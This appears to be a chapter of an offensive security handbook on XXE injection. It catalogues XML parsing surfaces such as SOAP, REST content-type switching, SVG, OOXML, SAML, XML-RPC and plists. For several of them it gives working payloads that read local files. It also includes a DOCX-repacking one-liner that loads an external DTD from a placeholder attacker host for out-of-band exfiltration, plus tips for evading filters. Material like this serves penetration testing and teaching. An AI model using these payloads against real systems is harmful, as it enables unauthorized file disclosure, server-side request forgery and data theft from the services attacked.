# Injection Surfaces — where XML gets parsed

XXE lives wherever an XML parser touches attacker-influenced bytes. Most of these
surfaces don't *look* like XML at the HTTP layer — that's exactly why they survive.
For each: how to spot it, how to inject, and the gotcha that bites.

**Golden rule:** if you can get a `DOCTYPE` to the parser, you have XXE. If you can't
(you only control one value), reach for **XInclude** (`05`). Always test
`/etc/hostname` first (single line, no metachars) before a messy multi-line file.

---

## 1. Raw XML request bodies ★

`Content-Type: text/xml` / `application/xml`. The obvious one: stock-check APIs,
legacy enterprise endpoints, mobile backends, sitemap/import tools.

- Inject a `DOCTYPE` before the root; reference `&xxe;` in any element you can see
  echoed. Test every node.
- ⚑ Keep the XML **well-formed** — a broken body is rejected before entities resolve.

## 2. SOAP / WSDL

SOAP is XML-over-HTTP; the envelope is parsed server-side, often by a DTD-happy
enterprise parser (Axis, CXF, .NET WCF, PHP SoapServer).

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
  <soap:Body><getUser><id>&xxe;</id></getUser></soap:Body>
</soap:Envelope>
```

- ⚑ The `DOCTYPE` must come in the right place (some stacks reject it after the
  declaration). HackTricks notes a **CDATA**-wrapped DOCTYPE trick for SOAP bodies.
- WSDL imports (`<xsd:import schemaLocation="…">`) are an SSRF/XXE surface too.

## 3. REST that quietly accepts XML (Content-Type switch) ★

An endpoint advertises JSON but the framework content-negotiates XML. **Flip the
header and the body:**

```http
POST /api/order HTTP/1.1
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<order><item>&xxe;</item></order>
```

- Works on Spring (`MappingJackson2XmlHttpMessageConverter` / JAXB), many .NET and
  Rails stacks, and anything using a shared (de)serializer. NetSPI's **Content-Type
  Converter** Burp extension automates the JSON→XML rewrite.
- ⚑ Match the JSON structure's root/element names; mirror field names the handler
  expects or it 400s before parsing entities.

## 4. SVG uploads ★

`image/svg+xml` is XML. Profile pictures, avatars, document logos, chart exports,
"upload an icon" — all candidate stored-XXE.

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="60">
  <text x="0" y="20">&xxe;</text>
</svg>
```

- Fires when the server **rasterizes/converts** the SVG (ImageMagick→`rsvg`/Inkscape,
  Apache Batik, headless Chrome). The entity ends up drawn into the PNG, or leaks OOB.
- ⚑ Many libraries disable entities; if the text renders empty, pivot to the **OOB
  parameter-entity** SVG variant (`08`) to still exfiltrate.

## 5. OOXML — DOCX / XLSX / PPTX ★

Office files are ZIP archives of XML parts. Target the part the server reads:

| Format | Inject into |
|---|---|
| DOCX | `word/document.xml` |
| XLSX | `xl/workbook.xml`, `xl/sharedStrings.xml` |
| PPTX | `ppt/presentation.xml` |

```
unzip doc.docx -d x && \
  sed -i '1a <!DOCTYPE r [<!ENTITY % d SYSTEM "http://‹YOUR-HOST›/x.dtd">%d;]>' x/word/document.xml && \
  (cd x && zip -r -u ../evil.docx .)
```

- ⚑ Rebuild with **`zip`**, not `7z` — some Office parsers reject 7z-rebuilt archives.
  Use **`oxml_xxe`** / **`docem`** to generate these (`09`).
- Fires on server-side document ingest, preview/thumbnail, text extraction, "import
  spreadsheet", resume parsers.

## 6. ODF (OpenDocument)

ODT/ODS/ODP are also ZIP+XML. Inject into `content.xml` (and `styles.xml`); repack the
same way. LibreOffice-based conversion servers parse these.

## 7. PDF / XMP metadata

PDFs carry **XMP** metadata as embedded XML (`<x:xmpmeta>…`). Tools that read XMP
(ExifTool pipelines, some PDF processors) may feed it to an XML parser. Inject a
`DOCTYPE` into the XMP packet. Niche but real on media/asset pipelines.

## 8. SAML responses ★

A `SAMLResponse` is base64'd (sometimes deflated) XML parsed by the SP. If the parser
resolves entities **before** (or regardless of) signature validation, XXE fires
pre-auth.

```xml
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <!DOCTYPE x [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
  <saml:Issuer>&xxe;</saml:Issuer> …
</samlp:Response>
```

- Base64- (and if needed deflate-) encode, URL-encode, and submit as the
  `SAMLResponse` param. Real CVEs: **SimpleSAMLphp CVE-2024-52806 / CVE-2024-52596**
  (unauth file read / SSRF via XXE in SAMLResponse,
  [advisory](https://simplesamlphp.org/security/202412-01)).
- ⚑ Often the SAML lib strips the DOCTYPE; test both the Response and nested
  `Assertion`. Signature-stripping may be required first — see `07` SAML section.

## 9. RSS / Atom feeds & feed importers

"Import feed by URL" or pasted feed XML → parsed server-side. Inject a `DOCTYPE` in the
feed. Also an SSRF surface via the fetch itself.

## 10. XML-RPC

`POST` with `<methodCall>`. WordPress-style `xmlrpc.php`, pingback, legacy APIs. Inject
a `DOCTYPE` ahead of `<methodCall>`; reference `&xxe;` in a `<string>` param.

## 11. Config / sitemap / data imports

Admin "import settings", `sitemap.xml` upload, bulk-user XML, plugin manifests
(Apache **Karaf** features deploy, **CVE-2018-11788**). These run with high privilege
and are frequently blind → straight to OOB exfil (`04`).

## 12. GPX / KML (geo files)

Fitness/mapping apps ingest GPX and KML — both XML. Upload a track/placemark file with
a `DOCTYPE`. Niche, high-reward on IoT/fitness backends.

## 13. Android / iOS property lists (plist)

`.plist` is XML (`<!DOCTYPE plist …>` is even legitimate). App backends and
device-management servers that parse uploaded plists are candidates. The native
`DOCTYPE` makes injection look innocuous.

## 14. JSON → XML coercion

Even without a Content-Type switch, some APIs internally transcode JSON to XML (or
accept a `?format=xml`), or a downstream microservice re-serializes your JSON as XML
and parses it. Watch for second-order XXE across service hops (`07`).

## 15. XPath / XSLT adjacency

Not XXE proper, but adjacent and often co-located:

- **XSLT** `<xsl:include>/<xsl:import>` and `document()` fetch external resources →
  SSRF/file read; some engines (Xalan/Saxon-PE) allow extension functions → RCE.
- **XPath injection** rides the same XML inputs — if you can inject into an XPath
  query, test it alongside XXE on the same parameter.

---

## Surface-discovery checklist

- Grep proxy history for `<?xml`, `text/xml`, `application/xml`, `+xml`, `soap`,
  `SAMLResponse`, `.svg`, `.docx`, `.xlsx`, `.xml` uploads.
- For every JSON endpoint, try the **Content-Type switch** (§3) once.
- For every file upload, ask "is this format XML underneath?" (SVG/OOXML/ODF/plist/
  GPX/KML/PDF-XMP — yes).
- Note which surfaces are **blind** (imports, async workers, SAML, thumbnailers) — plan
  OOB from the start (`04`).
